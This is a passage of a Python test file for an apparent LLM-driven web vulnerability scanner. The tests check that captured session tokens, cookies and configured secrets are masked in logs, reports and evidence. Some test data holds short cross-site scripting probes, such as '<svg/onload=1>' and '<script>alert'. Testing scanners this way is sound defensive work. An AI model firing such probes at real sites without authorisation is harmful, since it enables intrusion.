            obj = json.loads(state_path.read_text(encoding="utf-8"))
            obj["test_values"] = None
            state_path.write_text(json.dumps(obj), encoding="utf-8")

    originals = {p.name: p.read_bytes() for p in out_dir.iterdir() if p.is_file()}
    emitted_statuses: list[str] = []

    class _FakeMonitor:
        def bind_scan_dir(self, _name):
            pass

        async def emit_status(self, message, _state="running"):
            emitted_statuses.append(output_masks.mask(url_scope.redact_secret_values(str(message))))

    observed: dict = {}

    def _build_llm(*_args, **_kwargs):
        observed["masked_at_llm_build"] = output_masks.mask(dummy_secret) != dummy_secret
        observed["url_masked_at_llm_build"] = url_scope.redact_secret_values(dummy_secret) != dummy_secret
        return SimpleNamespace(model="stub")

    def _stop_and_inspect(scanner, *_args):
        observed["runtime_present"] = scanner.test_value_runtime is not None
        observed["restored_masked"] = output_masks.mask(dummy_secret) != dummy_secret
        observed["harness_redacted"] = (
            scanner._harness is not None
            and dummy_secret not in scanner._harness._redact_runtime(f"seen {dummy_secret}")
        )
        raise RuntimeError("stop_before_browser")

    stream = io.StringIO()
    with contextlib.redirect_stdout(stream), contextlib.redirect_stderr(stream), patch(
        "wscan.llm_agent_browser._build_llm", _build_llm
    ), patch(
        "wscan.llm_agent_browser.check_agent_config_directory", return_value=(True, "")
    ), patch.object(AgentBrowserScanner, "_open_experience_memory", _stop_and_inspect):
        engine = AgentEngine(
            target_url,
            checks=[],
            llm_provider="openai_compatible",
            llm_base_url="http://127.0.0.1:9/v1",
            llm_model="stub",
            max_steps=5,
            output_dir=str(out_dir),
            open_report=False,
            monitor=_FakeMonitor(),
            resume=True,
            test_values=None if case == "resume_valid_from_checkpoint_only" else valid_cfg,
            test_value=None if case == "resume_valid_from_checkpoint_only" else ["q=normal-override"],
        )
        assert engine.test_value_runtime is None
        if case in ("resume_missing", "resume_corrupt"):
            asyncio.run(engine.run())
        elif is_recon:
            with pytest.raises(RuntimeError, match="stop_before_browser"):
                asyncio.run(engine.run_recon())
        else:
            with pytest.raises(RuntimeError, match="stop_before_browser"):
                asyncio.run(engine.run())

    console_text = stream.getvalue()
    assert dummy_secret not in console_text
    assert all(dummy_secret not in msg for msg in emitted_statuses)
    assert observed.get("masked_at_llm_build") is True
    assert observed.get("url_masked_at_llm_build") is True
    if case in ("resume_missing", "resume_corrupt"):
        assert {p.name: p.read_bytes() for p in out_dir.iterdir() if p.is_file()} == originals
    else:
        assert observed.get("runtime_present") is True
        assert observed.get("restored_masked") is True
        if case != "resume_legacy":
            assert observed.get("harness_redacted") is True
    # 終了時に登録が解除されていること
    assert output_masks.mask(dummy_secret) == dummy_secret
    assert url_scope.redact_secret_values(dummy_secret) == dummy_secret


def test_c1_legacy_checkpoint_resume_emits_single_notice_without_values(
    tmp_path, monkeypatch
):
    """C1: 旧形式 checkpoint（test_values=null）の再開で指定値を使わないときは拒否せず、
    理由を表示と記録に 1 回ずつ残し、秘密値も通常値も出力しない。指定無しのときは出さない。"""
    import contextlib
    import io
    import shutil
    from unittest.mock import patch
    from wscan.agent_engine import AgentEngine

    env_name = "WSCAN_TV_LEGACY_C1"
    dummy_secret = "dummy-c1-secret-value-55555"
    override_val = "unique-c1-override-token-777"
    monkeypatch.setenv(env_name, dummy_secret)
    valid_cfg = _valid_env_test_values_config(env_name)

    seed_dir = tmp_path / "seed"
    with patch("wscan.llm_agent_browser._build_llm", return_value=SimpleNamespace(model="stub")), patch(
        "wscan.llm_agent_browser.check_agent_config_directory", return_value=(True, "")
    ), patch.object(
        AgentBrowserScanner, "_open_experience_memory", side_effect=RuntimeError("stop_before_browser")
    ):
        with pytest.raises(RuntimeError, match="stop_before_browser"):
            asyncio.run(
                AgentEngine(
                    "http://127.0.0.1:9/",
                    checks=[],
                    llm_provider="openai_compatible",
                    llm_base_url="http://127.0.0.1:9/v1",
                    llm_model="stub",
                    max_steps=5,
                    output_dir=str(seed_dir),
                    open_report=False,
                    test_values=valid_cfg,
                    test_value=[f"q={override_val}"],
                ).run()
            )
    state_path = seed_dir / "agent_state.json"
    obj = json.loads(state_path.read_text(encoding="utf-8"))
    obj["test_values"] = None
    state_path.write_text(json.dumps(obj), encoding="utf-8")

    # Case 1: 設定・指定値あり → 拒否せず、表示と記録に 1 回ずつ通知し、値は出さない。
    with_values_dir = tmp_path / "legacy_with_values"
    shutil.copytree(seed_dir, with_values_dir)
    captured_overrides: list[dict] = []
    captured_notes: list[list[str]] = []

    def _inspect_and_stop(scanner, *_args):
        captured_overrides.append(dict(scanner.test_value_runtime.state["overrides"]))
        captured_notes.append(list(getattr(scanner, "_observability_notes", ())))
        raise RuntimeError("stop_before_browser")

    stream = io.StringIO()
    with contextlib.redirect_stdout(stream), contextlib.redirect_stderr(stream), patch(
        "wscan.llm_agent_browser._build_llm", return_value=SimpleNamespace(model="stub")
    ), patch(
        "wscan.llm_agent_browser.check_agent_config_directory", return_value=(True, "")
    ), patch.object(AgentBrowserScanner, "_open_experience_memory", _inspect_and_stop):
        engine = AgentEngine(
            "http://127.0.0.1:9/",
            checks=[],
            llm_provider="openai_compatible",
            llm_base_url="http://127.0.0.1:9/v1",
            llm_model="stub",
            max_steps=5,
            output_dir=str(with_values_dir),
            open_report=False,
            resume=True,
            test_values=valid_cfg,
            test_value=[f"q={override_val}"],
        )
        with pytest.raises(RuntimeError, match="stop_before_browser"):
            asyncio.run(engine.run())

    console_text = stream.getvalue()
    assert captured_overrides == [{}]
    assert console_text.count("Legacy checkpoint has no saved test_values snapshot") == 1
    assert captured_notes == [["test_value_legacy_resume_ignored_supplied_values"]]
    assert dummy_secret not in console_text
    assert override_val not in console_text
    events_path = with_values_dir / "agent_events.jsonl"
    assert events_path.is_file()
    events_text = events_path.read_text(encoding="utf-8")
    assert events_text.count("legacy_checkpoint_no_test_values_snapshot_supplied_values_ignored") == 1
    assert dummy_secret not in events_text
    assert override_val not in events_text

    # Case 2: 設定・指定値なし → 通知を出さない。
    without_values_dir = tmp_path / "legacy_without_values"
    shutil.copytree(seed_dir, without_values_dir)
    empty_notes: list[list[str]] = []

    def _inspect_empty_and_stop(scanner, *_args):
        empty_notes.append(list(getattr(scanner, "_observability_notes", ())))
        raise RuntimeError("stop_before_browser")

    stream_empty = io.StringIO()
    with contextlib.redirect_stdout(stream_empty), contextlib.redirect_stderr(stream_empty), patch(
        "wscan.llm_agent_browser._build_llm", return_value=SimpleNamespace(model="stub")
    ), patch(
        "wscan.llm_agent_browser.check_agent_config_directory", return_value=(True, "")
    ), patch.object(AgentBrowserScanner, "_open_experience_memory", _inspect_empty_and_stop):
        engine_empty = AgentEngine(
            "http://127.0.0.1:9/",
            checks=[],
            llm_provider="openai_compatible",
            llm_base_url="http://127.0.0.1:9/v1",
            llm_model="stub",
            max_steps=5,
            output_dir=str(without_values_dir),
            open_report=False,
            resume=True,
        )
        with pytest.raises(RuntimeError, match="stop_before_browser"):
            asyncio.run(engine_empty.run())

    assert "Legacy checkpoint has no saved test_values snapshot" not in stream_empty.getvalue()
    assert empty_notes == [[]]


def test_capture_tokens_selective_masking_preserves_findings_and_cleans_up(tmp_path):
    """_capture_tokens が JSON 文字列を境界検証し、セッション秘密だけを伏せ込み登録し、
    一般語（dark / true）を伏せず、Finding を消さず、終了時・例外時に解除する。"""
    from unittest.mock import AsyncMock, patch
    from wscan import output_masks, url_scope
    from wscan.agent_engine import AgentEngine, _redact_artifact_values
    from wscan.auth_detect import _detect_token_diff
    from wscan.llm_agent_browser import AgentFinding, AgentScanResult

    dummy_session = "dummy-session-token-f2-987654"
    dummy_diff_token = "dummy-custom-auth-diff-654321"
    dummy_json_jwt = "dummy-nested-access-token-112233"

    async def _eval_tokens(_script):
        return json.dumps([
            {"storage": "local", "key": "session", "value": dummy_session},
            {"storage": "local", "key": "theme", "value": "dark"},
            {"storage": "local", "key": "debug", "value": "true"},
            {"storage": "local", "key": "status", "value": "enabled"},
            {"storage": "local", "key": "max_tokens", "value": "1234567890"},
            {"storage": "local", "key": "auth_bundle", "value": json.dumps({"access_token": dummy_json_jwt, "theme": "dark"})},
            {"storage": "local", "key": "opaque_login_sid", "value": dummy_diff_token},
            "malformed-non-dict-entry",
            {"storage": "local", "key": "", "value": "missing-key-entry"},
        ])

    fake_browser = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=SimpleNamespace(evaluate=_eval_tokens))
    )
    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])
    spec = AgentRunSpec(
        target_url="https://app.example.test",
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="none",
        model="stub",
        max_steps=5,
    )
    scanner._harness = AgentHarness(tmp_path / "h", spec)

    with url_scope.secret_scope(), output_masks.scope():
        tokens = asyncio.run(scanner._capture_tokens(fake_browser))
        # 壊れた要素・空キー要素は除かれ、正しい形の辞書だけが残る。
        assert all(isinstance(t, dict) and t.get("key") for t in tokens)
        assert len(tokens) == 7
        assert _detect_token_diff([], tokens) is True

        # 名前か値の形がセッション秘密に当たるものだけが伏せ対象になる。
        collected = scanner._collect_session_secrets()
        assert dummy_session in collected
        assert dummy_diff_token in collected
        assert dummy_json_jwt in collected
        for non_secret in ("dark", "true", "enabled", "1234567890"):
            assert non_secret not in collected
            assert output_masks.mask(non_secret) == non_secret
            assert url_scope.redact_secret_values(non_secret) == non_secret

        for secret_val in (dummy_session, dummy_diff_token, dummy_json_jwt):
            assert output_masks.mask(secret_val) != secret_val
            assert url_scope.redact_secret_values(secret_val) == secret_val  # ページ由来は入れない
            assert secret_val not in scanner._harness._redact_runtime(f"leaked {secret_val}")

        safe = _redact_artifact_values(
            {"summary": f"theme=dark debug=true s={dummy_session} d={dummy_diff_token}"},
            [],
        )
        assert dummy_session not in safe["summary"]
        assert dummy_diff_token not in safe["summary"]
        assert "dark" in safe["summary"]
        assert "true" in safe["summary"]

    # スコープ終了時に解除されていること
    for secret_val in (dummy_session, dummy_diff_token, dummy_json_jwt):
        assert output_masks.mask(secret_val) == secret_val
        assert url_scope.redact_secret_values(secret_val) == secret_val

    # 例外終了時にも解除されること
    with pytest.raises(RuntimeError, match="boom"):
        with url_scope.secret_scope(), output_masks.scope():
            asyncio.run(scanner._capture_tokens(fake_browser))
            assert output_masks.mask(dummy_session) != dummy_session
            raise RuntimeError("boom")
    assert output_masks.mask(dummy_session) == dummy_session
    assert url_scope.redact_secret_values(dummy_session) == dummy_session

    # Agent が見つけた Finding は消さず、表示・保存時だけ token を伏せること
    finding_with_token = AgentFinding(
        check_type="xss",
        severity="high",
        url=f"https://app.example.test/search?s={dummy_session}",
        field_name="q",
        payload="<svg/onload=1>",
        evidence=f"theme=dark reflected {dummy_session}",
    )
    fake_result = AgentScanResult(
        target_url="https://app.example.test",
        findings=[finding_with_token],
        steps_taken=1,
        success=True,
        final_summary=f"theme=dark debug=true quoted {dummy_session}",
    )

    out_dir = tmp_path / "engine_out"
    with patch("wscan.llm_agent_browser.AgentBrowserScanner") as mock_scanner_cls:
        inst = mock_scanner_cls.return_value
        inst.run = AsyncMock(return_value=fake_result)
        inst._collect_session_secrets = lambda: (dummy_session,)
        inst._network_guard_errors = ()
        inst._observability_notes = ()
        engine = AgentEngine(
            "https://app.example.test",
            checks=["xss"],
            output_dir=str(out_dir),
            open_report=False,
        )
        asyncio.run(engine.run())

    evidence = json.loads((out_dir / "evidence.json").read_text(encoding="utf-8"))
    summary = (out_dir / "agent_summary.md").read_text(encoding="utf-8")
    assert len(evidence["findings"]) == 1
    assert dummy_session not in json.dumps(evidence)
    assert dummy_session not in summary
    assert "dark" in summary
    assert "true" in summary


def test_f3_real_page_api_shape_and_missing_url_never_creates_empty_point(tmp_path):
    """F3: 実物の browser-use 0.12 Page（url/content/body/context 無し、get_url/evaluate のみ）と
    fake Page の両方を扱い、URL 取得不能時は空 URL の検査点を作らず理由を残す。"""
    from wscan.agent_scanner_tools import AgentScannerTools

    class _RealLikePage:
        """実物の browser_use.actor.page.Page と同じく url/content/body/context を持たない。"""
        async def get_url(self):
            return "https://app.example.test/items?id=42"

        async def evaluate(self, script, *_args):
            if "document.documentElement" in script:
                return json.dumps({"ok": True, "html": "<html><body><h1>Items</h1></body></html>"})
            if "document.forms" in script:
                return json.dumps([
                    {
                        "i": 0,
                        "action": "https://app.example.test/items",
                        "method": "POST",
                        "fields": [{"name": "note", "type": "text"}],
                    }
                ])
            return "[]"

    class _RealLikeSession:
        def __init__(self, page):
            self._page = page

        async def get_current_page(self):
            return self._page

        async def get_current_page_url(self):
            return "https://app.example.test/items?id=42"

        async def cookies(self):
            return [{"name": "sid", "value": "cookie-123456"}]

        async def export_storage_state(self):
            return {"cookies": [{"name": "sid", "value": "cookie-123456"}], "origins": []}

    real_page = _RealLikePage()
    assert not any(hasattr(real_page, attr) for attr in ("url", "content", "body", "context"))
    session = _RealLikeSession(real_page)

    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])
    scanner._active_session = session
    url, body = asyncio.run(scanner._capture_url_and_body(session))
    assert url == "https://app.example.test/items?id=42"
    assert "<h1>Items</h1>" in body
    assert scanner._observability_notes == []

    cookies = asyncio.run(scanner._capture_cookies(session))
    assert cookies == [{"name": "sid", "value": "cookie-123456"}]
    asyncio.run(scanner._capture_auth_state(session))
    assert scanner.captured_cookies == [{"name": "sid", "value": "cookie-123456"}]
    assert scanner.captured_storage_state.get("cookies")

    spec = AgentRunSpec(
        target_url="https://app.example.test",
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="none",
        model="stub",
        max_steps=5,
    )
    harness = AgentHarness(tmp_path / "real_like", spec)
    tools = AgentScannerTools(scanner, harness, permission_boundary=scanner._permission_boundary)
    assert asyncio.run(tools._current_page_url()) == "https://app.example.test/items?id=42"
    asyncio.run(tools.observe_page())
    assert harness.state.coverage_gaps == []
    assert tools.points
    assert all(p.get("url") == "https://app.example.test/items?id=42" for p in tools.points.values())

    # URL が取れない Page では空 URL の点を作らず、coverage gap と理由を残す。
    class _BrokenUrlPage:
        async def evaluate(self, script, *_args):
            if "location.href" in script:
                return ""
            return json.dumps([{"i": 0, "action": "/x", "method": "POST", "fields": [{"name": "q", "type": "text"}]}])

    broken_session = SimpleNamespace(get_current_page=lambda: asyncio.sleep(0, result=_BrokenUrlPage()))
    scanner._active_session = broken_session
    broken_harness = AgentHarness(tmp_path / "broken_url", spec)
    broken_tools = AgentScannerTools(scanner, broken_harness, permission_boundary=scanner._permission_boundary)
    assert asyncio.run(broken_tools._current_page_url()) == ""
    assert any(n.startswith("agent_capture_failed:page_url:") for n in scanner._observability_notes)
    asyncio.run(broken_tools.observe_page())
    assert broken_tools.points == {}
    assert "injection_point_discovery_failed" in broken_harness.state.coverage_gaps
    assert any(g.startswith("page_url_unavailable:") for g in broken_harness.state.coverage_gaps)

    # HTML が取れない場合も空文字を正常扱いにせず理由を残す。
    b_url, b_body = asyncio.run(scanner._capture_url_and_body(broken_session))
    assert b_url == "" and b_body == ""
    assert any(n.startswith("agent_capture_failed:page:") for n in scanner._observability_notes)


@pytest.mark.parametrize(
    "raw_value",
    ["", "   ", "{", "null", "{}", "1", '["not-a-dict"]', '[{"i":0,"fields":"not-a-list"}]'],
)
def test_f4_invalid_evaluate_results_record_gap_and_block_secret_input(
    tmp_path, monkeypatch, raw_value
):
    """F4: 空文字・壊れた JSON・null・違う型は正常な「フォームなし」と区別して
    coverage gap / error を残し、秘密値の入力を進めない。"""
    from wscan.agent_scanner_tools import AgentScannerTools

    env_name = "WSCAN_TV_F4_SECRET"
    monkeypatch.setenv(env_name, "dummy-f4-secret-value-12345")
    valid_cfg = _valid_env_test_values_config(env_name)

    async def _bad_eval(_script, *_args):
        return raw_value

    page = SimpleNamespace(url="https://app.example.test/form", evaluate=_bad_eval)
    node = SimpleNamespace(tag_name="input", attributes={"name": "q", "type": "text"})
    browser = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=page),
        get_current_page_url=lambda: asyncio.sleep(0, result=page.url),
        get_element_by_index=lambda _idx: asyncio.sleep(0, result=node),
    )

    policy = ScopePolicy(target_urls=("https://app.example.test",))
    pb = PermissionBoundary("agent", scope_policy=policy)
    scanner = SimpleNamespace(
        target_url=page.url,
        target_urls=["https://app.example.test"],
        access_urls=[],
        exclude_urls=[],
        exclude_fields=[],
        checks=["xss"],
        extra_headers={},
        auth_user="",
        auth_pass="",
        login_url="",
        proxy="",
        _active_session=browser,
    )
    spec = AgentRunSpec(
        target_url=page.url,
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="none",
        model="stub",
        max_steps=5,
    )
    harness = AgentHarness(tmp_path / "f4_obs", spec)
    tools = AgentScannerTools(scanner, harness, permission_boundary=pb)
    asyncio.run(tools.observe_page())
    assert tools.points == {}
    assert "injection_point_discovery_failed" in harness.state.coverage_gaps

    advisor = AgentTestValueAdvisor(
        runtime=ValueRuntime(valid_cfg),
        target_urls=("https://app.example.test",),
        scope_policy=policy,
        permission_boundary=pb,
    )
    suggestion = advisor.suggest(
        field_name="q",
        field_type="text",
        url=page.url,
        method="POST",
        form_action="/submit",
    )
    assert suggestion["status"] == "suggested"
    binding_id = suggestion["value"]["binding_id"]
    assert binding_id.startswith("tvb_")
    live, err = asyncio.run(advisor._inspect_live_context(browser, 0))
    assert live is None and err != ""
    res = asyncio.run(advisor.input_bound(0, binding_id, browser_session=browser))
    assert res["status"] == "denied"
    assert res["reason"].startswith("form_context_inspect_failed:")


def test_f4_valid_empty_forms_and_explicit_no_form_dict_succeed(tmp_path):
    """F4: 正しい「フォームなし」（observe_page の [] / live_context の {in_form: false}）は
    エラーや coverage gap にしない。"""
    from wscan.agent_scanner_tools import AgentScannerTools

    async def _valid_empty_eval(_script, *args):
        if args:
            return json.dumps({"in_form": False})
        return json.dumps([])

    page = SimpleNamespace(url="https://app.example.test/noform", evaluate=_valid_empty_eval)
    node = SimpleNamespace(tag_name="input", attributes={"name": "q", "type": "text"})
    browser = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=page),
        get_current_page_url=lambda: asyncio.sleep(0, result=page.url),
        get_element_by_index=lambda _idx: asyncio.sleep(0, result=node),
    )
    policy = ScopePolicy(target_urls=("https://app.example.test",))
    pb = PermissionBoundary("agent", scope_policy=policy)
    scanner = SimpleNamespace(
        target_url=page.url,
        target_urls=["https://app.example.test"],
        access_urls=[],
        exclude_urls=[],
        exclude_fields=[],
        checks=["xss"],
        extra_headers={},
        auth_user="",
        auth_pass="",
        login_url="",
        proxy="",
        _active_session=browser,
    )
    spec = AgentRunSpec(
        target_url=page.url,
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="none",
        model="stub",
        max_steps=5,
    )
    harness = AgentHarness(tmp_path / "f4_valid_empty", spec)
    tools = AgentScannerTools(scanner, harness, permission_boundary=pb)
    asyncio.run(tools.observe_page())
    assert harness.state.coverage_gaps == []

    advisor = AgentTestValueAdvisor(
        runtime=ValueRuntime(),
        target_urls=("https://app.example.test",),
        scope_policy=policy,
        permission_boundary=pb,
    )
    live, err = asyncio.run(advisor._inspect_live_context(browser, 0))
    assert err == ""
    assert live is not None
    assert live["form_action"] == ""
    assert live["form_method"] == ""


def test_login_changed_ordinary_values_are_not_masked_but_irregular_token_is():
    """ログイン前後で変わっただけの一般語は伏せず、形が秘密の値は名前が普通でも伏せる。"""
    from wscan import output_masks, url_scope
    from wscan.auth_detect import _detect_token_diff

    ordinary = {"view": "dashboard", "lang": "English", "role": "administrator", "last_page": "/search"}
    irregular = "q7Zr2LmX9aVb4NcT8pWd1KsE6yHu3JfG"
    items = [{"storage": "local", "key": k, "value": v} for k, v in ordinary.items()]
    items.append({"storage": "local", "key": "ui_state", "value": irregular})
    # 秘密らしい名前に対象の host を置かれても、scanner は自分の対象 URL を渡して除く。
    items.append({"storage": "local", "key": "session", "value": "app.example.test"})

    async def _eval(_script):
        return json.dumps(items)

    browser = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=SimpleNamespace(evaluate=_eval))
    )
    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])
    with url_scope.secret_scope(), output_masks.scope():
        tokens = asyncio.run(scanner._capture_tokens(browser))
        # 変化そのものはログイン判定の材料として残る。
        assert _detect_token_diff([], tokens) is True
        assert scanner._collect_session_secrets() == (irregular,)
        for value in ordinary.values():
            assert output_masks.mask(value) == value
            assert url_scope.redact_secret_values(value) == value
        assert output_masks.mask(irregular) != irregular


def test_capture_failures_reach_report_and_closing_warning_once(tmp_path, capsys):
    """取得失敗は理由ごとに 1 回だけ残り、レポートと終了時の警告に出る。ページ未生成は騒がない。"""
    from unittest.mock import AsyncMock, patch
    from wscan.agent_engine import AgentEngine
    from wscan.llm_agent_browser import AgentScanResult

    async def _boom(*_args):
        raise RuntimeError("secret-detail-must-not-appear")

    failing = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=SimpleNamespace(evaluate=_boom)),
        cookies=_boom,
        export_storage_state=_boom,
    )
    no_page = SimpleNamespace(get_current_page=lambda: asyncio.sleep(0, result=None))
    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])

    async def _drive():
        await scanner._capture_tokens(no_page)
        await scanner._capture_tokens(None)
        assert scanner._observability_notes == []
        for _ in range(2):
            await scanner._capture_tokens(failing)
            await scanner._capture_auth_state(failing)
            await scanner._capture_url_and_body(failing)

    asyncio.run(_drive())
    notes = list(scanner._observability_notes)
    assert len(notes) == len(set(notes))
    assert {n.split(":")[1] for n in notes} == {"token", "cookie", "storage", "page"}
    assert "secret-detail-must-not-appear" not in json.dumps(notes)

    result = AgentScanResult(
        target_url="https://app.example.test", findings=[], steps_taken=1,
        success=True, final_summary="done",
    )
    with patch("wscan.llm_agent_browser.AgentBrowserScanner") as cls:
        inst = cls.return_value
        inst.run = AsyncMock(return_value=result)
        inst._collect_session_secrets = lambda: ()
        inst._network_guard_errors = ()
        inst._observability_notes = notes
        engine = AgentEngine(
            "https://app.example.test", checks=["xss"],
            output_dir=str(tmp_path), open_report=False,
        )
        asyncio.run(engine.run())

    console_text = capsys.readouterr().out
    assert "agent_capture_failed:token:" in console_text
    assert "agent_capture_failed" in (tmp_path / "report.html").read_text(encoding="utf-8")


def test_nested_and_list_storage_json_tokens_are_extracted():
    """入れ子・配列・二重エンコードの token も拾い、同じ JSON の一般語は拾わない。"""
    from wscan.agent_page_bridge import extract_session_secret_values

    blob = {
        "user": {"name": "administrator", "lang": "English"},
        "manager": {"accessToken": "dummy-nested-111111"},
        "items": [{"refresh_token": "dummy-listed-222222"}],
        "wrapped": json.dumps({"id_token": "dummy-double-333333"}),
    }
    got = extract_session_secret_values([
        {"key": "app_state", "value": json.dumps(blob)},
        {"key": "auth_tokens", "value": json.dumps(["dummy-array-444444"])},
        {"key": "deep", "value": "[" * 100000},
    ])
    assert set(got) == {
        "dummy-nested-111111", "dummy-listed-222222",
        "dummy-double-333333", "dummy-array-444444",
    }


def test_cookie_secrets_need_secret_name_shape_or_http_only():
    """Cookie は名前・形・HttpOnly で選ぶ。"""
    from wscan.agent_page_bridge import session_cookie_secrets

    irregular = "q7Zr2LmX9aVb4NcT8pWd1KsE6yHu3JfG"
    cookies = [
        {"name": "lang", "value": "English"},
        {"name": "theme", "value": "midnight", "httpOnly": False},
        {"name": "session", "value": "dummy-session-111"},
        {"name": "zz", "value": irregular},
        {"name": "custom", "value": "dummy-http-only", "httpOnly": True},
        {"name": "quoted", "value": '"dummy-quoted-222"', "httpOnly": True},
    ]
    assert set(session_cookie_secrets(cookies)) == {
        "dummy-session-111", irregular, "dummy-http-only",
        "dummy-quoted-222", '"dummy-quoted-222"',
    }


def test_name_only_matches_reject_target_urls_and_non_token_text():
    """名前だけで当たる値に対象 URL の一部や文を置かれても登録しない。形が秘密なら登録する。"""
    from wscan.agent_page_bridge import extract_session_secret_values, session_cookie_secrets

    target = "https://user:pw@app.example.test/admin/panel?x=1#frag"
    irregular = "q7Zr2LmX9aVb4NcT8pWd1KsE6yHu3JfG"
    planted = [
        "https://app.example.test/admin/panel", "app.example.test", "/admin/panel",
        "reflected cross site", "<script>alert", 'say"quoted', "bad-\ud800-value",
    ]
    for value in planted:
        items = [{"key": "session", "value": value}]
        cookie = [{"name": "session", "value": value, "httpOnly": True}]
        assert extract_session_secret_values(items, target_urls=[target]) == (), value
        assert session_cookie_secrets(cookie, target_urls=[target]) == [], value
    got = extract_session_secret_values([
        {"key": "session", "value": "Bearer dummy-bearer-tail-333"},
        {"key": "x", "value": irregular},
    ], target_urls=[target, "https://app.example.test/" + irregular])
    assert set(got) == {"dummy-bearer-tail-333", irregular}


def test_captured_cookies_are_masked_without_url_scope_registration(tmp_path):
    """取得した Cookie は output_masks と harness へ入り、url_scope へは入らない。"""
    from wscan import output_masks, url_scope
    from wscan.agent_page_bridge import user_cookie_values

    state = tmp_path / "state.json"
    state.write_text(json.dumps({"cookies": [{"name": "a", "value": "from-state-file"}]}))
    scanner = AgentBrowserScanner(
        "https://app.example.test", checks=["xss"], storage_state=str(state),
        extra_headers={"Cookie": "locale=from-header; l=ja"},
    )
    assert user_cookie_values(scanner) == ["from-header", "from-state-file"]
    scanner._harness = AgentHarness(tmp_path / "h", AgentRunSpec(
        "agent", "https://app.example.test", (), (), (), (), (), "none", "stub", 1))
    secret = "dummy-http-only-444"
    browser = SimpleNamespace(cookies=[
        {"name": "lang", "value": "English"},
        {"name": "zz", "value": secret, "httpOnly": True},
    ])
    with url_scope.secret_scope(), output_masks.scope():
        asyncio.run(scanner._capture_cookies(browser))
        assert scanner._collect_session_secrets() == (secret,)
        assert output_masks.mask(secret) != secret
        assert url_scope.redact_secret_values(secret) == secret
        assert secret not in scanner._harness._redact_runtime(secret)
        assert output_masks.mask("English") == "English"


@pytest.mark.parametrize("initial", ["a1b2c", json.dumps({"token": "dummy-json-initial-1"})])
def test_hybrid_handoff_keeps_masking_rotated_cookie_values(tmp_path, initial):
    """引き継いだ Cookie は初期値の形に依らず名前を採用し、更新後の値も伏せる。"""
    from wscan import output_masks, url_scope
    from wscan.engine import ScanEngine, _store_synced_cookies

    rotated = "dummy-rotated-session-777"
    with url_scope.secret_scope(), output_masks.scope():
        engine = ScanEngine(
            "https://app.example.test", checks=["xss"],
            handoff_cookies=[{"name": "sid", "value": initial, "domain": "app.example.test",
                              "path": "/", "httpOnly": True}],
            output_dir=str(tmp_path), open_report=False,
        )
        engine._protected_access_candidate = lambda: ""
        asyncio.run(engine._seed_and_verify_handoff_cookies(None))
        assert "sid" in engine.session_cookie_names
        assert url_scope.redact_secret_values(initial) != initial
        _store_synced_cookies(engine, "sid=" + rotated)
        assert url_scope.redact_secret_values(rotated) != rotated
        assert url_scope.redact_finding_dict({"evidence": rotated})["evidence"] != rotated


def test_parallel_scans_do_not_mask_each_others_artifacts():
    """別の検査が持つ秘密で成果物を書き換えない。例外で抜けても解除する。"""
    from wscan import output_masks, url_scope
    from wscan.agent_engine import _redact_artifact_values

    secret = "dummy-other-scan-secret-5"
    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])

    async def _drive():
        registered, done = asyncio.Event(), asyncio.Event()

        async def owner():
            with pytest.raises(RuntimeError):
                with url_scope.secret_scope(), output_masks.scope():
                    scanner._register_session_secrets([secret])
                    assert _redact_artifact_values(secret, []) != secret
                    registered.set()
                    await done.wait()
                    raise RuntimeError("boom")

        async def other():
            await registered.wait()
            with url_scope.secret_scope(), output_masks.scope():
                assert _redact_artifact_values({"url": secret}, []) == {"url": secret}
            done.set()

        await asyncio.gather(owner(), other())

    asyncio.run(_drive())
    assert output_masks.mask(secret) == secret
    assert url_scope.redact_secret_values(secret) == secret


@pytest.mark.parametrize("raw", [
    [{}],
    [{"i": 0, "action": "/a", "method": "GET", "fields": [{}]}],
    [{"i": 0, "action": "/a", "method": "GET", "fields": [{"name": ""}]}],
    [{"i": 0, "action": {}, "method": "GET", "fields": []}],
    [{"action": "/a", "method": "GET", "fields": []}],
    [{"i": 0, "action": "/a", "fields": []}],
    [{"i": 0, "action": "/a", "method": "GET"}],
])
def test_observe_page_requires_form_and_field_metadata(tmp_path, raw):
    from wscan.agent_scanner_tools import AgentScannerTools

    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])

    async def _eval(_script):
        return json.dumps(raw)

    page = SimpleNamespace(url="https://app.example.test/form?x=1", evaluate=_eval)
    scanner._active_session = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=page))
    harness = AgentHarness(tmp_path, AgentRunSpec(
        "agent", page.url, (), (), (), (), (), "none", "stub", 1))
    tools = AgentScannerTools(scanner, harness, permission_boundary=scanner._permission_boundary)
    asyncio.run(tools.observe_page())
    assert "injection_point_discovery_failed" in harness.state.coverage_gaps
    assert not tools.points


def test_storage_and_cookie_read_failures_are_recorded_by_reason():
    """片方の storage が読めなくても読めた側は使い、Cookie の形の崩れは理由で区別する。"""
    from wscan.agent_page_bridge import capture_browser_cookies

    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])

    async def _eval(_script):
        return json.dumps([
            {"storage": "local", "error": "SecurityError"},
            {"storage": "session", "key": "session", "value": "dummy-session-side-9"},
        ])

    browser = SimpleNamespace(
        get_current_page=lambda: asyncio.sleep(0, result=SimpleNamespace(evaluate=_eval)))
    tokens = asyncio.run(scanner._capture_tokens(browser))
    assert [t["key"] for t in tokens] == ["session"]
    assert scanner._observability_notes == [
        "agent_capture_failed:token:local_storage_unreadable:SecurityError"]

    for raw, reason in (
